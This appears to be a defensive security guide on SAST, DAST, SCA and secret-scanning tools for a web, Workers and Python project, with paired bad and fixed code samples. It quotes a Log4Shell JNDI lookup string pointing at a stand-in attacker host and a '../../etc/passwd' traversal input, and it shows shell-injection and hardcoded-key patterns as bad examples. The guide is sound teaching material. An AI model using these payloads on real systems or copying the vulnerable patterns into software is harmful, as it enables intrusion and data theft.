# SAST, DAST & SCA Tooling

> **Category**: testing-monitoring-response · **Stack**: Cross · **OWASP/CWE**: OWASP A03:2025 (Software Supply Chain Failures), A05:2025 (Injection), A08:2025 (Software/Data Integrity Failures) · CWE-1395 (Vulnerable Third-Party Component), CWE-798 (Hardcoded Credentials) · **Severity**: High · **Investing-relevance**: Catches Log4Shell-class dependency CVEs, hardcoded API keys (FRED_API_KEY fallback), and injection bugs in CI before they ship to Cloudflare.

## Profile

### What It Is

Automated security testing tooling falls into four complementary families. None replaces the others; mature programs run all of them.

- **SAST (Static Application Security Testing)** — analyzes source code or bytecode without running it. Finds injection sinks, hardcoded secrets, unsafe deserialization, and broken crypto by tracing data flow. Examples: Semgrep, CodeQL, Bandit, `eslint-plugin-security`.
- **DAST (Dynamic Application Security Testing)** — probes a running app from the outside, like an attacker with no source access. Finds runtime issues SAST can't see: misconfigured headers, auth bypass, reflected XSS. Examples: OWASP ZAP, Burp Suite.
- **SCA (Software Composition Analysis)** — inventories your dependencies and matches them against vulnerability databases. The single highest-ROI category because most code in a modern app is third-party. Examples: Snyk, Dependabot, `pip-audit`, `npm audit`.
- **IAST (Interactive Application Security Testing)** — instruments the app at runtime (agent in the process) to observe data flow during functional/E2E tests. Lower false-positive rate than SAST/DAST but needs an agent and exercised code paths.

Add **secret scanning** as a cross-cutting fifth pillar (TruffleHog, Gitleaks, GitHub Secret Protection) — it spans source, git history, and CI.

### Why It Matters (impact / blast radius)

The blast radius of skipping these tools is the entire application plus its supply chain. A single vulnerable transitive dependency can give an attacker RCE on every host that runs your code — **CVE-2021-44228 (Log4Shell)** is the canonical example, scoring CVSS 10.0 and exploitable through a log line. SCA would have flagged it the moment it landed in your lockfile.

For the `investing` project specifically:
- A hardcoded `FRED_API_KEY` fallback in `core/config.py` is exactly what secret scanning and SAST catch — and exactly what leaks when the repo is shared or open-sourced.
- Unvalidated input reaching the Supabase `service_role` key path (which bypasses RLS) is an injection sink SAST traces.
- Missing security headers on the Next.js edge and the unauthenticated-feeling POST endpoints are DAST findings.

### Where It Appears (affected stacks/components)

| Layer | Tooling that applies |
|---|---|
| Next.js 15 / React 19 (web) | Semgrep, CodeQL, `eslint-plugin-security`, `npm audit`, Dependabot, ZAP/Burp against the deployed Pages app |
| Cloudflare Workers + Hono (api) | Semgrep, CodeQL, `npm audit`, ZAP/Burp against `api.stockpickers.app` |
| Python CLI (`investing.py`, `container.py`) | Bandit, Semgrep, `pip-audit`, Snyk |
| Supabase migrations / SQL | Semgrep custom rules, secret scanning on connection strings |
| Git history & CI | TruffleHog, Gitleaks, GitHub Secret Protection |

### Key References (OWASP/CWE/CVE IDs)

- **OWASP Top 10:2025** — A03 Software Supply Chain Failures (new), A05 Injection, A08 Software/Data Integrity Failures.
- **CWE-1395** Dependency on Vulnerable Third-Party Component; **CWE-798** Use of Hard-coded Credentials; **CWE-502** Deserialization of Untrusted Data; **CWE-917** Expression Language Injection.
- **CVE-2021-44228 (Log4Shell)** — Apache Log4j2 JNDI RCE, affects 2.0-beta9 – 2.14.1, fully fixed in 2.17.1, CVSS 10.0.

## Attack Surface & Techniques

### Attack Vectors

The tooling defends against these classes; understanding them is how you triage findings.

1. **Vulnerable dependencies** — a published CVE in a direct or transitive package. Attackers scan public deployments for known-vulnerable versions and exploit them at scale. SCA is the primary defense.
2. **Injection sinks** — user input flowing into SQL, shell, template, or deserialization without sanitization. SAST taint analysis traces source → sink.
3. **Leaked secrets** — API keys, tokens, or service-role keys committed to source or git history. Secret scanners detect them; live-credential verification (TruffleHog) confirms which are still active.
4. **Runtime misconfiguration** — missing CSP/HSTS, verbose error pages, auth bypass, CORS wildcards. Only visible to DAST hitting the live app.
5. **Supply-chain tampering** — typosquatted packages, dependency confusion, malicious post-install scripts. SCA plus lockfile pinning and provenance checks.

### Real-World Examples / CVEs

- **CVE-2021-44228 (Log4Shell)** — A logged string like `${jndi:ldap://attacker/x}` triggered Log4j2 to fetch and execute remote code via JNDI. Affected 2.0-beta9 through 2.14.1; the complete fix is 2.17.1 (2.15/2.16 had follow-on bypasses). CVSS 10.0, CWE-502/CWE-917. Any SCA tool with a lockfile flags this instantly — the lesson is that you must *run* SCA continuously, not once.
- **Hardcoded credentials class (CWE-798)** — the `investing` repo's `FRED_API_KEY` fallback in `core/config.py` is a textbook secret-scanning hit. Gitleaks/TruffleHog catch the literal; the live-verification step tells you whether it's been used and must be rotated.

> Do not cite version numbers or CVE IDs you cannot confirm. When unsure, describe the issue class (e.g., "a known RCE in this package version") and let the tool's database supply the exact ID at scan time.

### Threat Model (who, what, severity)

- **Who**: opportunistic mass scanners (dependency CVEs, exposed secrets), targeted attackers (injection, auth bypass), and supply-chain actors (malicious packages).
- **What**: RCE via vulnerable deps, data exfiltration via injection, account/credential takeover via leaked secrets, full DB compromise if a `service_role` key leaks.
- **Severity**: High overall. A leaked Supabase service-role key or an unpatched RCE-class dependency is Critical for the affected service. Most SAST style findings are Medium until proven exploitable.

## Mitigations

### Primary Defenses

- [ ] **SCA on every PR and a daily/weekly scheduled scan** (`npm audit` / `pip-audit` in CI, plus Snyk or Dependabot) — dependencies become vulnerable *after* you merge, so re-scan on a schedule, not only on change.
- [ ] **Dependabot (or Renovate) enabled** to auto-open update PRs from the GitHub Advisory Database; gate merges behind CI.
- [ ] **SAST on every PR** — Semgrep for fast multi-language coverage, CodeQL for deep JS/TS taint analysis, Bandit for the Python CLI.
- [ ] **Secret scanning with push protection** (GitHub Secret Protection) plus TruffleHog/Gitleaks in CI and at least one full git-history scan.
- [ ] **DAST in staging** — schedule OWASP ZAP baseline scans against the deployed Pages app and the Hono API; reserve Burp for manual pre-release pentests.
- [ ] **Fail the build on new High/Critical findings only** — block on *introduced* issues, warn on pre-existing, so the gate stays credible and isn't ignored.
- [ ] **Pin and lock dependencies** (`package-lock.json`, `requirements.txt`/`uv.lock`) so SCA results are reproducible and dependency confusion is harder.

### Secure Code Patterns

Fix the underlying issue, not just the scanner warning. SAST flags the sink; you remove it.

```python
# BAD — Bandit B602/B604: shell injection via untrusted input (CWE-78)
import subprocess
def fetch_ticker(symbol: str):
    subprocess.run(f"curl https://api/quote/{symbol}", shell=True)  # symbol is user input
```

```python
# GOOD — no shell, args passed as a list; Bandit clean
import subprocess
def fetch_ticker(symbol: str):
    # validate first, then pass args as a list (no shell interpretation)
    if not symbol.isalnum():
        raise ValueError("invalid symbol")
    subprocess.run(["curl", f"https://api/quote/{symbol}"], check=True)  # noqa handled by validation
```

```python
# BAD — CWE-798 hardcoded secret with fallback; secret scanners + Bandit flag this
FRED_API_KEY = os.getenv("FRED_API_KEY", "a1b2c3d4e5f6g7h8i9j0")  # real-looking key in source
```

```python
# GOOD — required env var, fail fast, nothing secret in source
FRED_API_KEY = os.environ["FRED_API_KEY"]  # raises KeyError if unset; rotate the leaked one
```

```typescript
// BAD — eslint-plugin-security: detect-non-literal-fs-filename + injection sink (CWE-22)
import fs from "node:fs";
export function readReport(name: string) {
  return fs.readFileSync(`/reports/${name}`); // path traversal: name = "../../etc/passwd"
}
```

```typescript
// GOOD — allow-list + path resolution check; eslint-plugin-security clean
import fs from "node:fs";
import path from "node:path";

const REPORTS_DIR = "/reports";
export function readReport(name: string) {
  const resolved = path.resolve(REPORTS_DIR, name);
  if (!resolved.startsWith(REPORTS_DIR + path.sep)) {
    throw new Error("invalid report name");
  }
  return fs.readFileSync(resolved);
}
```

### Defense in Depth

No single tool is complete:
- SAST has false negatives on framework-specific flows; CodeQL's semantic analysis catches some Semgrep misses and vice versa — run both for high-value code.
- DAST only sees exercised endpoints; pair it with good API route coverage and authenticated scan profiles so ZAP reaches gated paths.
- SCA only covers *known* CVEs; combine with lockfile pinning, package provenance/SLSA where available, and review of new dependencies.
- IAST closes the SAST/DAST gap when you have solid E2E tests — the instrumented agent confirms exploitability and slashes false positives.

### Detection & Monitoring

- Centralize findings in one place (GitHub code scanning / Security tab, or a dashboard) so SARIF output from Semgrep, CodeQL, ZAP, and `npm audit` lands together and is de-duplicated.
- Track **mean time to remediate** per severity; an SCA program that opens PRs no one merges is theater.
- Alert on *new* secret-scan hits immediately (push protection blocks at commit time; CI scanning is the backstop).
- Wire scan failures into the same alerting as the rest of your security logging — see file 54 (logging) and OWASP A09:2025 *Security Logging and Alerting Failures*.

## How to Apply

### Decision Checklist

- **Picking a SAST tool?** Default to **Semgrep** for breadth and speed across the Next.js + Workers + Python stack; add **CodeQL** for deep TS/JS taint analysis (free on public repos, native GitHub Actions); add **Bandit** as a fast Python-only linter in pre-commit. Use `eslint-plugin-security` (+ `eslint-plugin-no-unsanitized`) in the IDE/pre-commit — it is a complement, not a SAST replacement.
- **Picking SCA?** Start free: `npm audit` + `pip-audit` + Dependabot. Add **Snyk** when you need container/IaC scanning, license policy, or better fix-PR ergonomics.
- **Picking DAST?** **OWASP ZAP** for automated CI/staging scans (free, scriptable); **Burp Suite Professional** for manual human-driven pentesting.
- **Secrets?** **Gitleaks** (fast, entropy + regex) in CI; **TruffleHog** when you need live-credential verification and 800+ detectors; **GitHub Secret Protection** for push protection if budget allows.
- **Gating policy?** Block PRs on *newly introduced* High/Critical only. Everything else is a warning with a tracked backlog.

### Common Mistakes

1. **Running SCA once instead of continuously.** Log4Shell-class CVEs are disclosed against versions you already shipped. Schedule re-scans.
2. **Failing the build on every finding.** Developers route around a noisy gate. Block only on new High/Critical; warn on the rest.
3. **Treating `eslint-plugin-security` as full SAST.** It's a fast linter with shallow analysis — keep Semgrep/CodeQL for real taint tracing.
4. **Scanning only the main branch.** Secrets and injection bugs enter on feature branches; scan PRs and full git history.
5. **Ignoring transitive dependencies.** Most CVEs are transitive. Ensure your SCA reads the full lockfile, not just direct deps.
6. **Suppressing findings without justification.** Every `# nosec` / `// eslint-disable` / Semgrep `nosemgrep` needs an inline reason and ideally a ticket — unaudited suppressions are how real bugs hide.
7. **DAST without auth.** An unauthenticated ZAP scan never reaches gated endpoints (e.g., the bearer-protected `/api/regenerate`). Configure an authenticated scan context.
8. **No false-positive triage process.** Findings pile up, the dashboard goes red, everyone tunes it out. Assign ownership and a SLA per severity.

### Integration with Other Topics

- **39-dependency-supply-chain** / **40-secret-management** — SCA and secret scanning are the enforcement arm of supply-chain and secrets policy.
- **11-security-headers-csp** — DAST (ZAP) verifies headers are actually present on the deployed edge app.
- **16-nextjs-middleware-authz** / **34-api-auth-patterns** — configure DAST authenticated contexts to test these gated paths.
- **28-supabase-rls** — SAST/secret scanning protect the `service_role` key that bypasses RLS; a leak here is Critical.
- **52-securing-vibecoded-checklist** — these tools are the automated backbone of the vibecoded-code review checklist.
- **54-security-logging-monitoring** / **55-detection-alerting** — route scan results into centralized logging/alerting (OWASP A09:2025).

## Resources

### Essential Reading

- OWASP Top 10:2025 — https://owasp.org/Top10/2025/ (A03 Supply Chain, A05 Injection, A08 Integrity Failures).
- NVD entry for Log4Shell — https://nvd.nist.gov/vuln/detail/CVE-2021-44228.
- CWE-1395 (Vulnerable Third-Party Component) and CWE-798 (Hard-coded Credentials) on https://cwe.mitre.org.
- OWASP API Security Top 10 (2023 edition, still current) — https://owasp.org/API-Security/editions/2023/en/0x11-t10/.

### Online Resources

- Semgrep — https://semgrep.dev/ (rules registry + CI integration).
- CodeQL — https://codeql.github.com/ (queries, GitHub Actions setup).
- Bandit — https://github.com/PyCQA/bandit (Python AST linter).
- OWASP ZAP — https://www.zaproxy.org/ (baseline + full scan automation).
- Snyk — https://snyk.io/ · pip-audit — https://github.com/pypa/pip-audit · TruffleHog — https://github.com/trufflesecurity/trufflehog · Gitleaks — https://github.com/gitleaks/gitleaks.

### Practice Exercises

1. **SCA baseline** — run `npm audit` against the web/api packages and `pip-audit` against the Python CLI. Triage every High/Critical: is it reachable, is a fixed version available, is it transitive?
2. **Catch the secret** — run Gitleaks over the full git history and confirm it flags the `FRED_API_KEY` fallback in `core/config.py`. Rotate the key and remove the fallback.
3. **Write a Semgrep rule** — author a custom rule that flags any direct use of the Supabase `service_role` key outside the designated auth/service module.
4. **Authenticated ZAP scan** — configure a ZAP context with a bearer token and scan the Hono API so the gated POST endpoints are actually exercised.
5. **Wire the CI gate** — add Semgrep + `npm audit` + Gitleaks to CI, upload SARIF to GitHub code scanning, and configure the build to fail only on newly introduced High/Critical findings.
